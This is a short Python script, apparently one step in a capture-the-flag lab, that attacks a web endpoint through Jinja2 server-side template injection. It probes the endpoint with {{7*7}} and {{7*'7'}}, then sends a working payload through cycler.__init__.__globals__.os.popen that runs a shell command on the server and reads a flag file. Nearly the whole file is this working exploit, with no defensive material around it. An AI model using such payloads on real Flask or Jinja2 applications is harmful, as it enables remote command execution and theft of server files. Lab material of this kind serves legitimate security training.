"""21 Server-side template injection (Jinja2): detect, fingerprint, reach os.popen."""
import html
import requests
from common import BASE, step, show, find_flag, done


def greet(name):
    return html.unescape(requests.get(f"{BASE}/greet", params={"name": name}).text)


step("Detect: arithmetic inside template delimiters")
show("{{7*7}}", greet("{{7*7}}"))
step("Fingerprint: {{7*'7'}} gives 7777777 in Jinja2 but 49 in Twig; then check for Flask's config")
show("{{7*'7'}}", greet("{{7*'7'}}"))
show("{{config.__class__}}", greet("{{config.__class__}}"))
step("Jinja2 confirmed. cycler.__init__.__globals__ exposes the os module")
payload = "{{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}}"
out = greet(payload)
show("payload", payload)
show("response", out)
done(find_flag(out))
